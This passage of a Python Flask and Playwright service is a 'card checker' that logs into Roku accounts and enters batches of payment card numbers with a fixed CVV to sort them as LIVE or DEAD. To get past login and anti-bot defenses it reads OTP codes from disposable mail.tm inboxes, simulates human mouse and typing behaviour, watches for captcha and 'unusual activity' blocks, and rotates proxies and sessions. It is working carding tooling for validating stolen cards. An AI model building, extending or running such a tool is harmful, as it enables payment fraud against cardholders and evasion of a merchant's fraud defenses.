                logger.warning("   ⚠️ Error temporal → ERROR_TEMP")
                self._capture_result_state(page, card_last4, 'error_temp')
                return 'ERROR_TEMP', 'temp_short_error'
            time.sleep(0.5)
        logger.warning(f"   ⚠️ Sin señal en {timeout}s → UNKNOWN")
        self._capture_result_state(page, card_last4, 'unknown')
        return 'UNKNOWN', 'no_signal_timeout'

    def _click_save_button(self, page):
        self._jiggle(page)
        self._human_delay(0.3, 0.8)
        for btn_sel in ['button[data-cy*="submit" i]',
                        'button[data-cy*="save" i]',
                        'button[type="submit"]']:
            try:
                btn = page.locator(btn_sel).first
                if btn.count() > 0 and btn.is_visible():
                    box = btn.bounding_box()
                    if box:
                        self._human_move_to(page, box['x'] + box['width'] / 2, box['y'] + box['height'] / 2)
                        self._human_delay(0.2, 0.5)
                    btn.click()
                    return True
            except Exception:
                continue
        for btn_text in ['Guardar', 'Continuar', 'Save', 'Agregar']:
            try:
                btn = page.get_by_role("button", name=re.compile(btn_text, re.IGNORECASE))
                if btn.count() > 0 and btn.first.is_visible():
                    btn.first.click()
                    return True
            except Exception:
                continue
        return False

    # ── LOGIN (flow v5.5 que funciona) ───────────────────────
    def _detect_otp_prompt(self, page):
        for kw in ['verification code', 'código de verificación', 'codigo de verificacion',
                   'enter the code', 'enter code', 'code we sent', 'código enviado',
                   'one-time', 'two-factor', '2-step', 'verifica tu identidad',
                   "verify it's you", 'ingresa el código']:
            try:
                loc = page.get_by_text(re.compile(kw, re.IGNORECASE))
                if loc.count() > 0 and loc.first.is_visible(timeout=200):
                    return True
            except Exception:
                pass
        for sel in ['input[autocomplete="one-time-code"]', 'input[name*="code" i]',
                    'input[id*="code" i]', 'input[name="otp"]', 'input[id="otp"]',
                    'input[inputmode="numeric"]']:
            try:
                loc = page.locator(sel).first
                if loc.count() > 0 and loc.is_visible():
                    return True
            except Exception:
                pass
        return False

    def _fill_otp(self, page, otp):
        for sel in ['input[autocomplete="one-time-code"]', 'input[name*="code" i]',
                    'input[id*="code" i]', 'input[name="otp"]', 'input[id="otp"]',
                    'input[inputmode="numeric"]']:
            try:
                loc = page.locator(sel).first
                if loc.count() > 0 and loc.is_visible():
                    loc.click()
                    self._human_delay(0.2, 0.4)
                    loc.fill(otp)
                    self._human_delay(0.3, 0.6)
                    logger.info("   ✅ OTP rellenado")
                    for txt in ['Verify', 'Verificar', 'Continue', 'Continuar',
                                'Submit', 'Enviar', 'Next', 'Siguiente']:
                        try:
                            btn = page.get_by_role("button", name=re.compile(txt, re.IGNORECASE))
                            if btn.count() > 0 and btn.first.is_visible():
                                btn.first.click()
                                logger.info(f"   ✅ Clic '{txt}' (OTP)")
                                return True
                        except Exception:
                            continue
                    try:
                        page.keyboard.press("Enter")
                        return True
                    except Exception:
                        pass
            except Exception:
                continue
        return False

    def _wait_login_outcome(self, page, email_client, timeout=150, initial_ignore_ids=None):
        """
        v8.0: NO navega post-OTP. Espera redirect natural de Roku.
        Si tras POST_OTP_REDIRECT_WAIT sigue en login → fuerza nav (última opción).
        """
        start = time.time()
        otp_attempted = False
        otp_completed_at = None
        natural_redirect_started_at = None
        ignored_ids = set(initial_ignore_ids or [])
        otp_retry_count = 0
        MAX_OTP_RETRIES = 2
        last_log = 0

        logger.info(f"   ⏳ Esperando outcome login (max {timeout}s, post-OTP redirect {POST_OTP_REDIRECT_WAIT}s)...")

        while time.time() - start < timeout:
            elapsed = int(time.time() - start)

            if elapsed - last_log >= 10:
                try:
                    url_now = page.url
                except Exception:
                    url_now = "<dead>"
                logger.info(f"   ⏳ [{elapsed}s] url={url_now[:75]} otp_attempted={otp_attempted}")
                last_log = elapsed

            try:
                cur = page.url.lower()
                if 'signin' not in cur and 'login' not in cur and 'otp' not in cur:
                    if any(k in cur for k in ['payment', 'account', 'home', '/my/']) or 'my.roku.com' in cur:
                        logger.info(f"   ✅ Login OK → {page.url}")
                        return True
            except Exception:
                pass

            if not otp_attempted and self._detect_otp_prompt(page):
                logger.info("🔐 OTP detectado → esperando email...")
                otp_attempted = True
                otp, _ = email_client.wait_for_otp(timeout=OTP_WAIT, ignore_ids=ignored_ids)
                if not otp:
                    logger.error("   ❌ OTP no llegó")
                    self._debug_shot(page, "otp_email_never_arrived")
                    return False
                if not self._fill_otp(page, otp):
                    logger.error("   ❌ No se pudo rellenar OTP")
                    return False
                otp_completed_at = time.time()
                natural_redirect_started_at = time.time()
                logger.info(f"   ⏳ OTP enviado. Esperando redirect NATURAL (máx {POST_OTP_REDIRECT_WAIT}s)...")
                continue

            # detección de error OTP
            if otp_completed_at and self._visible_text(page, r'c[oó]digo (?:que ingresaste )?es incorrecto|c[oó]digo incorrecto|invalid code|incorrect code'):
                if otp_retry_count >= MAX_OTP_RETRIES:
                    logger.error("   ❌ Máximo retries OTP")
                    return False
                logger.warning(f"   🔄 OTP incorrecto, retry {otp_retry_count+1}/{MAX_OTP_RETRIES}")
                ignored_ids.update(email_client.mark_all_seen())
                for txt in ['Reenviar código', 'Resend code', 'Resend', 'Reenviar']:
                    try:
                        btn = page.get_by_role("button", name=re.compile(txt, re.IGNORECASE)).first
                        if btn.count() > 0 and btn.is_visible():
                            btn.click()
                            self._human_delay(0.8, 1.5)
                            break
                    except Exception:
                        continue
                otp, _ = email_client.wait_for_otp(timeout=OTP_WAIT, ignore_ids=ignored_ids)
                if not otp:
                    return False
                if not self._fill_otp(page, otp):
                    return False
                otp_completed_at = time.time()
                otp_retry_count += 1
                continue

            # 🔑 post-OTP: si no hay redirect tras POST_OTP_REDIRECT_WAIT → forzar nav
            if otp_completed_at and natural_redirect_started_at:
                elapsed_since_otp = time.time() - natural_redirect_started_at
                if elapsed_since_otp > POST_OTP_REDIRECT_WAIT:
                    try:
                        cur = page.url.lower()
                        if 'signin' in cur or 'login' in cur or 'otp' in cur:
                            logger.warning(f"   ⚠️ Sin redirect tras {POST_OTP_REDIRECT_WAIT}s → forzando nav...")
                            page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=30000)
                            time.sleep(3)
                            cur = page.url.lower()
                            if 'signin' not in cur and 'login' not in cur:
                                logger.info(f"   ✅ Login OK (forzado) → {page.url}")
                                return True
                            logger.error(f"   ❌ Sigue en login tras forzar: {page.url}")
                            return False
                    except Exception as e:
                        logger.debug(f"   force nav: {e}")

            time.sleep(0.8)

        try:
            final_url = page.url
        except Exception:
            final_url = "<dead>"
        logger.error(f"   ❌ Timeout login ({timeout}s). URL: {final_url}")
        self._debug_shot(page, "login_timeout_final")
        return False

    def _check_keep_logged_in(self, page):
        logger.info("🔒 Checkbox 'Mantener sesión iniciada'...")
        for txt in [r'mantener la sesi[oó]n iniciada', r'keep me signed in',
                    r'keep me logged in', r'recordarme']:
            try:
                label = page.get_by_text(re.compile(txt, re.IGNORECASE)).first
                if label.count() == 0 or not label.is_visible():
                    continue
                try:
                    inp = label.locator('xpath=ancestor-or-self::label').locator(
                        'input[type="checkbox"]').first
                    if inp.count() > 0:
                        if inp.is_checked():
                            logger.info("   ✅ Ya marcado")
                            return True
                        inp.check(force=True, timeout=3000)
                        logger.info("   ✅ Marcado")
                        return True
                except Exception:
                    pass
                try:
                    label.click(timeout=3000)
                    logger.info("   ✅ Click label")
                    return True
                except Exception:
                    pass
            except Exception:
                continue
        for sel in [
            'input[type="checkbox"][id*="remember" i]',
            'input[type="checkbox"][name*="remember" i]',
            'input[type="checkbox"][id*="keep" i]',
        ]:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0 or not loc.is_visible():
                    continue
                if loc.is_checked():
                    return True
                loc.check(force=True, timeout=3000)
                logger.info(f"   ✅ Checkbox marcado ({sel})")
                return True
            except Exception:
                continue
        logger.info("   ℹ️ No se encontró checkbox")
        return False

    def login_existing_account(self, page, email, password, email_id, mailtm_password=None):
        """
        v8.0: flow de login basado en v5.5 (que funciona).
        - warmup antes de fill
        - human_type char-by-char
        - checkbox antes de submit
        - submit simple: role button + Enter
        """
        email_client = MailTMEmail(email_id=email_id, email_addr=email, password=mailtm_password)
        logger.info(f"🔑 Login → {email}")

        mark_result = {'ids': set()}
        mark_done = threading.Event()

        def _bg_mark():
            try:
                mark_result['ids'] = email_client.mark_all_seen()
            except Exception as e:
                logger.warning(f"⚠️ mark_all_seen bg: {e}")
            finally:
                mark_done.set()

        threading.Thread(target=_bg_mark, daemon=True).start()

        try:
            page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=60000)
        except PlaywrightTimeout:
            pass
        self._human_delay(1.5, 3.0)
        self._warmup(page, seconds=4)

        if 'signin' not in page.url.lower() and 'login' not in page.url.lower():
            logger.info(f"   ✅ Ya había sesión → {page.url}")
            mark_done.wait(timeout=5)
            return True

        logger.info("   ⏳ Rellenando email...")
        if not self._try_fill(
            page,
            ['input[type="email"]', 'input#email', 'input[name="email"]', 'input[name="username"]'],
            email, "EMAIL",
        ):
            self._debug_shot(page, "login_email_fill_failed")
            return False
        self._human_delay(0.5, 1.2)

        password_visible = False
        for sel in ['input[type="password"]', 'input#password', 'input[name="password"]']:
            try:
                loc = page.locator(sel).first
                if loc.count() > 0 and loc.is_visible():
                    password_visible = True
                    break
            except Exception:
                pass

        if not password_visible:
            for txt in ['Next', 'Siguiente', 'Continue', 'Continuar']:
                try:
                    btn = page.get_by_role("button", name=re.compile(txt, re.IGNORECASE))
                    if btn.count() > 0 and btn.first.is_visible():
                        btn.first.click()
                        self._human_delay(1.5, 2.5)
                        break
                except Exception:
                    continue
            for sel in ['input[type="password"]', 'input#password']:
                try:
                    loc = page.locator(sel).first
                    if loc.count() > 0 and loc.is_visible():
                        password_visible = True
                        break
                except Exception:
                    pass

        if not password_visible:
            logger.error("   ❌ No apareció campo password")
            self._debug_shot(page, "login_password_not_visible")
            return False

        logger.info("   ⏳ Rellenando password...")
        if not self._try_fill(
            page,
            ['input[type="password"]', 'input#password', 'input[name="password"]'],
            password, "PASSWORD",
        ):
            self._debug_shot(page, "login_password_fill_failed")
            return False
        self._human_delay(0.5, 1.2)

        self._check_keep_logged_in(page)

        logger.info("📧 Recuperando lista de emails leídos...")
        mark_done.wait(timeout=15)
        initial_ignored = mark_result['ids']
        logger.info(f"📧 {len(initial_ignored)} mensajes ignorados")

        try:
            url_at_submit = page.url
        except Exception:
            url_at_submit = ""

        # Submit simple: role button → Enter fallback
        submitted = False
        for txt in ['Sign In', 'Iniciar sesión', 'Iniciar Sesión', 'Log In', 'Login',
                    'Continuar', 'Continue', 'Submit']:
            try:
                btn = page.get_by_role("button", name=re.compile(txt, re.IGNORECASE))
                if btn.count() > 0 and btn.first.is_visible():
                    box = btn.first.bounding_box()
                    if box:
                        self._human_move_to(page, box['x'] + box['width'] / 2, box['y'] + box['height'] / 2)
                        self._human_delay(0.2, 0.5)
                    btn.first.click()
                    logger.info(f"   ✅ Clic '{txt}'")
                    submitted = True
                    break
            except Exception:
                continue

        if not submitted:
            try:
                page.keyboard.press("Enter")
                logger.info("   ✅ Enter (submit fallback)")
                submitted = True
            except Exception:
                pass

        if not submitted:
            self._debug_shot(page, "login_submit_FAILED")
            logger.error("   ❌ Ninguna estrategia de submit funcionó")
            return False

        self._human_delay(0.5, 1.0)
        self._debug_shot(page, "post_submit")

        # Confirmar submit (12s)
        post_submit_deadline = time.time() + 12
        submit_signal = None
        while time.time() < post_submit_deadline:
            try:
                if page.url != url_at_submit:
                    submit_signal = f"URL → {page.url[:80]}"
                    logger.info(f"   ✅ Submit confirmado: {submit_signal}")
                    break
                if self._detect_otp_prompt(page):
                    submit_signal = "OTP prompt visible"
                    logger.info(f"   ✅ Submit confirmado: {submit_signal}")
                    break
                for pat in [r'unusual activity', r'actividad inusual',
                            r'try again later', r'intenta (?:de nuevo|m[áa]s tarde)',
                            r'suspicious', r'sospechos',
                            r'too many (?:attempts|requests)', r'demasiados intentos',
                            r'captcha', r'robot', r'blocked', r'bloquead[oa]']:
                    if self._visible_text(page, pat):
                        submit_signal = f"block:{pat}"
                        logger.warning(f"   🚨 Bloqueo: '{pat}'")
                        break
                if submit_signal:
                    break
            except Exception:
                pass
            time.sleep(0.3)

        if submit_signal and submit_signal.startswith("block:"):
            logger.error(f"   ❌ Roku bloqueó: {submit_signal}")
            self._debug_shot(page, "login_blocked")
            return False

        if not submit_signal:
            logger.warning("   ⚠️ Sin señal directa en 12s — delegando a outcome loop")

        return self._wait_login_outcome(
            page, email_client, timeout=OTP_WAIT + 30,
            initial_ignore_ids=initial_ignored,
        )

    # ── NAVEGACIÓN ──────────────────────────────────────────
    def _ensure_login_after_reload(self, page, account_info):
        if not self._page_is_auth(page):
            return True
        logger.warning(f"   ⚠️ Re-login mismo contexto")
        try:
            ok = self.login_existing_account(
                page, account_info['email'], account_info['password'],
                account_info.get('email_id'), account_info.get('mailtm_password'),
            )
            if ok:
                logger.info("   ✅ Re-login OK")
                if 'payment/account' not in page.url.lower():
                    try:
                        page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=20000)
                        self._human_delay(1.0, 2.0)
                    except Exception:
                        pass
                return True
            return False
        except Exception as e:
            logger.error(f"   ❌ Excepción re-login: {e}")
            return False

    def _navigate_to_payment_page(self, page, account_info=None):
        if self._page_is_auth(page):
            if account_info and account_info.get('password'):
                try:
                    return self.login_existing_account(
                        page, account_info['email'], account_info['password'],
                        account_info.get('email_id'), account_info.get('mailtm_password'),
                    )
                except Exception as e:
                    logger.error(f"   ❌ Re-login excepción: {e}")
            return False

        if 'payment/account' in page.url.lower():
            st = self._wait_for_login_state(page, timeout_s=3)
            if st == 'logged_in':
                return True
            if st == 'auth':
                return False
            try:
                page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=20000)
                self._human_delay(1.0, 2.0)
                st = self._wait_for_login_state(page, timeout_s=5)
                return st != 'auth'
            except Exception:
                return False

        if 'my.roku.com/account' not in page.url.lower():
            try:
                page.goto(ROKU_ACCOUNT_URL, wait_until='domcontentloaded', timeout=20000)
                self._human_delay(1.0, 2.0)
            except PlaywrightTimeout:
                pass

        if self._page_is_auth(page):
            return False

        try:
            payment_btn = page.locator(
                'p[data-cy="payment-title"], '
                'a[href*="/payment"], '
                'button:has-text("Actualizar métodos de pago")'
            ).first
            if payment_btn.count() > 0 and payment_btn.is_visible():
                payment_btn.click()
                self._human_delay(1.0, 2.0)
        except Exception:
            pass

        if 'payment/account' not in page.url.lower():
            try:
                page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=20000)
                self._human_delay(0.8, 1.5)
            except PlaywrightTimeout:
                pass

        st = self._wait_for_login_state(page, timeout_s=3)
        return st in ('logged_in', 'unknown')

    def _ensure_modal_ready(self, page, account_info=None):
        if self._modal_is_open(page):
            logger.info("   ✅ Modal YA abierto → reutilizando")
            return True

        if not self._navigate_to_payment_page(page, account_info=account_info):
            logger.error("   ❌ No llegamos a payment")
            self._debug_shot(page, "nav_failed_final")
            return False

        if self._modal_is_open(page):
            logger.info("   ✅ Modal abierto tras navegar")
            return True

        if self._open_card_panel_normal(page):
            return True

        if self._click_replace_payment_method(page):
            return True

        logger.warning("   ⚠️ Panel no abre → reload + retry")
        reload_ok = False
        try:
            page.reload(wait_until='domcontentloaded', timeout=15000)
            reload_ok = True
            self._human_delay(1.0, 2.0)
        except Exception as e:
            logger.warning(f"   ⚠️ Reload falló: {e}")

        if not reload_ok:
            logger.error("   ❌ Reload timeout → página muerta, abortando")
            return False

        if self._page_is_auth(page):
            if account_info and not self._ensure_login_after_reload(page, account_info):
                return False

        if self._open_card_panel_normal(page):
            return True

        logger.error("   ❌ Panel no abre tras reload+retry")
        return False

    # ── PAYMENT FLOW ────────────────────────────────────────
    def _process_payment(self, page, cards, account_info=None):
        PP = self.PAYMENT_PAUSE
        logger.info(f"💰 Iniciando pago ({len(cards)} tarjeta(s))...")
        self._last_result_screenshot = None

        # v5.5: settle antes de cualquier acción
        self._human_settle(page, seconds=2)

        if not self._ensure_modal_ready(page, account_info=account_info):
            logger.error("❌ No se pudo tener modal abierto")
            self._ensure_screenshot(page, "modal_open_failed")
            return [], 'panel_open_failed'

        has_live = False
        last_exp = None
        results = []
        close_reason = None

        for idx, card_line in enumerate(cards):
            parts = card_line.split('|')
            if len(parts) < 4:
                continue
            card_number, exp_month, exp_year = parts[0], parts[1], parts[2]
            if len(exp_year) == 3:
                exp_year = "2030"
            exp_date = f"{exp_month}/{exp_year}"
            card_last4 = card_number[-4:]
            logger.info(f"   💳 Tarjeta {idx + 1}/{len(cards)}: ****{card_last4}")

            final_result = 'UNKNOWN'
            final_reason = 'not_processed'

            for attempt in range(1, MAX_RETRIES_PER_CARD + 1):
                try:
                    if not self._modal_is_open(page):
                        logger.info("   📂 Modal cerrado → reabriendo...")
                        if has_live:
                            self._click_replace_payment_method(page)
                        else:
                            self._open_card_panel_normal(page)
                        self._human_delay(PP, PP * 1.2)

                    if not self._fill_card_number_smart(page, card_number):
                        logger.warning("   ⚠️ Falló fill número")
                        if attempt < MAX_RETRIES_PER_CARD:
                            continue
                        final_reason = 'fill_card_number_failed'
                        break

                    if idx == 0 or exp_date != last_exp:
                        if self._fill_mui_input(
                            page, ['input#roku-pay-card-form-expiration'],
                            exp_date, "Fecha exp",
                        ):
                            last_exp = exp_date

                    self._fill_mui_input(
                        page, ['input#roku-pay-card-form-cvv'], FIXED_CVV, "CVV",
                    )
                    self._ensure_address_filled(page)

                    if not self._click_save_button(page):
                        if attempt < MAX_RETRIES_PER_CARD:
                            continue
                        final_reason = 'save_button_failed'
                        break

                    status, reason = self._detect_payment_result(page, card_last4, timeout=20)
                    final_result = status
                    final_reason = reason

                    if status == 'LIVE':
                        has_live = True
                        try:
                            self._close_modal_x(page)
                        except Exception:
                            pass
                        break
                    elif status == 'DEAD':
                        logger.info("   ℹ️ DEAD → modal queda abierto para siguiente")
                        break
                    elif status == 'ERROR_TEMP':
                        logger.info("   ⚠️ ERROR_TEMP → cerrar modal, reload")
                        self._close_modal_x(page)
                        reload_ok = False
                        try:
                            page.reload(wait_until='domcontentloaded', timeout=15000)
                            reload_ok = True
                        except Exception as e:
                            logger.warning(f"   ⚠️ Reload falló: {e}")
                        if not reload_ok:
                            final_reason = 'reload_timeout_page_dead'
                            close_reason = 'reload_timeout_page_dead'
                            break
                        self._human_delay(1.0, 2.0)
                        if account_info and self._page_is_auth(page):
                            if not self._ensure_login_after_reload(page, account_info):
                                final_reason = 'relogin_failed'
                                break
                        if 'payment/account' not in page.url.lower():
                            try:
                                page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=20000)
                                self._human_delay(1.0, 2.0)
                            except Exception:
                                pass
                        break
                    else:  # UNKNOWN
                        break

                except Exception as e:
                    logger.error(f"   ❌ Error intento {attempt}: {e}")
                    try:
                        self._close_modal_x(page)
                    except Exception:
                        pass
                    if attempt >= MAX_RETRIES_PER_CARD:
                        final_reason = f'exception: {str(e)[:80]}'
                        break
                    continue

            results.append({
                'card': f"****{card_last4}", 'status': final_result, 'reason': final_reason,
            })
            logger.info(f"   📌 ****{card_last4} → {final_result} ({final_reason})")

            if final_result == 'ERROR_TEMP':
                self._consecutive_temp_errors += 1
                if self._consecutive_temp_errors >= MAX_CONSECUTIVE_TEMP_ERRORS:
                    close_reason = 'consecutive_temp_errors'
                    logger.warning(f"🚪 {MAX_CONSECUTIVE_TEMP_ERRORS} ERROR_TEMP consecutivos → rotar sesión")
                    break
            else:
                self._consecutive_temp_errors = 0

            self._human_delay(PP, PP * 1.2)

        logger.info("=" * 60)
        for r in results:
            logger.info(f"   {r['card']} → {r['status']} ({r['reason']})")
        logger.info("=" * 60)

        if not self._last_result_screenshot:
            self._ensure_screenshot(page, close_reason or "batch_done_no_screenshot")
        return results, close_reason


# ================================================================
# ENDPOINTS
# ================================================================
@app.route('/')
def index():
    return jsonify({
        "status": "online", "version": "8.0", "mode": "checker-only",
        "headless": HEADLESS,
        "slow_mo": SLOW_MO,
        "proxy_enabled": PROXY_ENABLED,
        "session_active": _worker_state['page'] is not None,
        "session_account": _worker_state['account_email'],
        "account_stats": account_store.stats(),
    })


@app.route('/api/health', methods=['GET'])
def health_check():
    return jsonify({
        'status': 'online', 'version': '8.0', 'headless': HEADLESS,
        'slow_mo': SLOW_MO,
        'session_active': _worker_state['page'] is not None,
        'session_account': _worker_state['account_email'],
        'account_stats': account_store.stats(),
        'proxy_enabled': PROXY_ENABLED,
        'proxy_host': PROXY_HOST if PROXY_ENABLED else None,
        'timestamp': datetime.now().isoformat(),
    })


@app.route('/api/proxy-test', methods=['GET'])
def proxy_test_endpoint():
    if not PROXY_ENABLED:
        return jsonify({'enabled': False, 'message': 'Proxy deshabilitado'})
    import requests as _requests
    proxy = _build_proxy_config()
    if not proxy:
        return jsonify({'enabled': False, 'error': 'config incompleta'}), 500
    proxy_url = f"http://{proxy['username']}:{proxy['password']}@{PROXY_HOST}:{PROXY_PORT}"
    proxies = {'http': proxy_url, 'https': proxy_url}
    try:
        r = _requests.get('http://httpbin.org/ip', proxies=proxies, timeout=20)
        return jsonify({
            'enabled': True, 'server': proxy['server'],
            'username_masked': proxy['username'][:60] + '...',
            'ip_response': r.json(),
        })
    except Exception as e:
        return jsonify({'enabled': True, 'error': str(e)}), 500


@app.route('/api/session-status', methods=['GET'])
def session_status_endpoint():
    try:
        return jsonify(_submit_to_worker(_w_session_status, timeout=30))
    except Exception:
        return jsonify({'active': False, 'account': None, 'created_at': None, 'last_used_at': None})


@app.route('/api/end-session', methods=['POST'])
def end_session_endpoint():
    try:
        _submit_to_worker(_w_end_session, timeout=60)
    except Exception as e:
        logger.warning(f"end-session: {e}")
    return jsonify({
        'success': True, 'session_active': False,
        'message': 'Sesión cerrada',
        'stats': account_store.stats(),
    })


@app.route('/api/cancel-current', methods=['POST'])
def cancel_current_endpoint():
    logger.warning("🚫 cancel-current")
    try:
        _submit_to_worker(_w_end_session, timeout=45)
    except Exception as e:
        logger.warning(f"cancel-current: {e}")
        _kill_orphan_chromium(reason="cancel_current")
    return jsonify({'success': True, 'message': 'Cancelado'})


@app.route('/api/status', methods=['GET'])
def get_status():
    return jsonify({'active': False, 'processed': 0, 'success': 0, 'error': 0, 'current': '', 'total': 0})


@app.route('/api/accounts', methods=['GET'])
def list_accounts_endpoint():
    status = request.args.get('status')
    accounts = account_store.list_accounts(status) if status else account_store.list_accounts()
    return jsonify({'stats': account_store.stats(), 'accounts': accounts})


@app.route('/api/accounts/import', methods=['POST'])
def import_accounts_endpoint():
    if not SYNC_TOKEN:
        return jsonify({'error': 'SYNC_TOKEN no configurado'}), 500
    if request.headers.get('X-Sync-Token', '') != SYNC_TOKEN:
        return jsonify({'error': 'Token inválido'}), 401
    data = request.json or {}
    accounts = data.get('accounts', [])
    if not isinstance(accounts, list):
        return jsonify({'error': 'accounts debe ser lista'}), 400
    return jsonify({'success': True, **account_store.import_accounts(accounts)})


@app.route('/api/accounts/export', methods=['GET'])
def export_accounts_endpoint():
    return jsonify(account_store.export_ready())


@app.route('/api/accounts/reset-in-use', methods=['POST'])
def reset_in_use_endpoint():
    return jsonify({'success': True, 'reset': account_store.reset_in_use()})


@app.route('/api/accounts/recover-stale', methods=['POST'])
def recover_stale_endpoint():
    data = request.json or {}
    n = account_store.recover_stale_in_use(minutes=int(data.get('minutes', 0)))
    return jsonify({'success': True, 'recovered': n, 'stats': account_store.stats()})


@app.route('/api/accounts/force-ready', methods=['POST'])
def force_ready_endpoint():
    data = request.json or {}
    email = data.get('email')
    if not email:
        return jsonify({'error': 'falta email'}), 400
    ok = account_store.force_ready(email)
    return jsonify({'success': ok, 'stats': account_store.stats()})


@app.route('/api/accounts/diagnose', methods=['GET'])
def diagnose_accounts_endpoint():
    try:
        all_accs = account_store.list_accounts()
        by_status = {}
        for a in all_accs:
            s = a.get('status', 'unknown')
            by_status[s] = by_status.get(s, 0) + 1
        return jsonify({'stats': account_store.stats(), 'total_accounts': len(all_accs), 'by_status': by_status})
    except Exception as e:
        return jsonify({'error': str(e)}), 500


@app.route('/api/accounts/nuke-ready', methods=['POST'])
def nuke_ready_endpoint():
    try:
        all_accs = account_store.list_accounts()
        forced = 0
        for acc in all_accs:
            email = acc.get('email')
            if email and acc.get('status') != 'ready':
                if account_store.force_ready(email):
                    forced += 1
        return jsonify({'success': True, 'forced': forced, 'stats': account_store.stats()})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)}), 500


@app.route('/api/warm-session', methods=['POST'])
def warm_session_endpoint():
    if not _check_lock.acquire(blocking=False):
        return jsonify({'success': False, 'status': 'BUSY'}), 429
    try:
        result = _submit_to_worker(_w_warm_session, timeout=600)
        if not result.get('success') and result.get('status') == 'NO_ACCOUNTS':
            return jsonify(result), 503
        return jsonify(result)
    except Exception as e:
        return jsonify({'success': False, 'status': 'ERROR', 'reason': str(e)[:120]}), 500
    finally:
        _check_lock.release()


@app.route('/api/check-card', methods=['POST'])
def check_card():
    data = request.json or {}
    card = (data.get('card') or '').strip()
    cards_body = data.get('cards')
    force_end = bool(data.get('end_session', False))

    if isinstance(cards_body, list) and cards_body:
        cards_to_process = [str(c).strip() for c in cards_body if c]
    elif card and '|' in card:
        cards_to_process = [card]
    elif cards_body == [] or (not card and not cards_body):
        cards_to_process = []
    else:
        cards_to_process = list(CARD_INPUTS)

    if force_end or not cards_to_process:
        try:
            _submit_to_worker(_w_end_session, timeout=60)
        except Exception:
            pass
        return jsonify({'success': True, 'status': 'SESSION_CLOSED', 'session_active': False, 'card_results': []})

    if not _check_lock.acquire(blocking=False):
        resp = jsonify({'success': False, 'status': 'BUSY', 'message': 'Verificación en progreso'})
        resp.headers['Retry-After'] = '60'
        return resp, 429

    try:
        try:
            wr = _submit_to_worker(_w_process_payment, cards_to_process, timeout=300)
        except TimeoutError as e:
            logger.error(f"❌ Worker timeout: {e}")
            _kill_orphan_chromium(reason="check_card_timeout")
            try:
                _worker_state.update({k: None for k in _worker_state})
            except Exception:
                pass
            return jsonify({'success': False, 'status': 'WORKER_TIMEOUT', 'reason': 'worker_timeout'}), 504
        except Exception as e:
            logger.error(f"❌ [check-card] worker error: {e}")
            return jsonify({'success': False, 'status': 'ERROR', 'reason': f'exception: {str(e)[:100]}'}), 500

        if wr.get('no_accounts'):
            resp = jsonify({'success': False, 'status': 'NO_ACCOUNTS',
                            'message': 'No hay cuentas ready.', 'stats': wr.get('stats', {})})
            resp.headers['Retry-After'] = '60'
            return resp, 503

        if not wr.get('ok'):
            return jsonify({
                'success': False, 'status': 'ERROR', 'reason': wr.get('reason', 'unknown'),
                'response': {
                    'screenshot': wr.get('screenshot'),
                    'screenshot_reason': wr.get('screenshot_reason'),
                    'screenshot_card': wr.get('screenshot_card'),
                },
            }), 500

        card_results = wr['card_results']
        close_reason = wr['close_reason']
        account_email = wr['email']

        if len(card_results) == 1:
            resp_status = card_results[0]['status']
            resp_reason = card_results[0]['reason']
        elif card_results:
            determined = [r for r in card_results if r['status'] in ('LIVE', 'DEAD')]
            if determined:
                resp_status = determined[0]['status']
                resp_reason = determined[0]['reason']
            else:
                resp_status = card_results[0]['status']
                resp_reason = card_results[0]['reason']
        else:
            resp_status = 'ERROR'
            resp_reason = close_reason or 'no_results'

        return jsonify({
            'success': resp_status in ('LIVE', 'DEAD'),
            'status': resp_status, 'reason': resp_reason,
            'message': f'{len(card_results)}/{len(cards_to_process)} procesada(s) en {account_email}',
            'email': account_email, 'card_results': card_results,
            'session_active': _worker_state['page'] is not None,
            'session_closed': close_reason is not None,
            'session_close_reason': close_reason,
            'processed_count': len(card_results), 'total_count': len(cards_to_process),
            'response': {
                'screenshot': wr.get('screenshot'),
                'screenshot_reason': wr.get('screenshot_reason'),
                'screenshot_card': wr.get('screenshot_card'),
            },
        })

    except Exception as e:
        logger.error(f"❌ [check-card] {e}")
        return jsonify({'success': False, 'status': 'ERROR', 'reason': f'exception: {str(e)[:100]}'}), 500
    finally:
        _check_lock.release()


# ── DEBUG SCREENSHOTS ─────────────────────────────────────
def _check_debug_token():
    provided = request.headers.get('X-Debug-Token', '') or request.args.get('token', '')
    return bool(DEBUG_BROWSE_TOKEN) and provided == DEBUG_BROWSE_TOKEN


@app.route('/api/debug/screenshots', methods=['GET'])
def debug_screenshots_list():
    if not _check_debug_token():
        return jsonify({'error': 'token inválido'}), 401
    try:
        if not os.path.isdir(DEBUG_SCREENSHOTS_DIR):
            return jsonify({'files': [], 'dir': DEBUG_SCREENSHOTS_DIR, 'total': 0})
        files = []
        for fname in sorted(os.listdir(DEBUG_SCREENSHOTS_DIR), reverse=True):
            if not fname.lower().endswith('.png'):
                continue
            fpath = os.path.join(DEBUG_SCREENSHOTS_DIR, fname)
            try:
                st = os.stat(fpath)
                files.append({'name': fname, 'size': st.st_size,
                              'mtime': datetime.fromtimestamp(st.st_mtime).isoformat()})
            except Exception:
                continue
        return jsonify({'total': len(files), 'dir': DEBUG_SCREENSHOTS_DIR, 'files': files[:300]})
    except Exception as e:
        return jsonify({'error': str(e)}), 500


@app.route('/api/debug/screenshots/<path:fname>', methods=['GET'])
def debug_screenshots_serve(fname):
    if not _check_debug_token():
        return jsonify({'error': 'token inválido'}), 401
    safe = os.path.basename(fname)
    if not safe.lower().endswith('.png'):
        return jsonify({'error': 'solo .png'}), 400
    fpath = os.path.join(DEBUG_SCREENSHOTS_DIR, safe)
    if not os.path.isfile(fpath):
        return jsonify({'error': 'no existe'}), 404
    return send_file(fpath, mimetype='image/png')


# ================================================================
# BOOT
# ================================================================
if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8080))
    logger.info("=" * 70)
    logger.info("🔍 v8.0 — BACK TO BASICS (slow_mo, human_type, no post-OTP nav)")
    logger.info(f"   HEADLESS: {HEADLESS}")
    logger.info(f"   SLOW_MO: {SLOW_MO}ms")
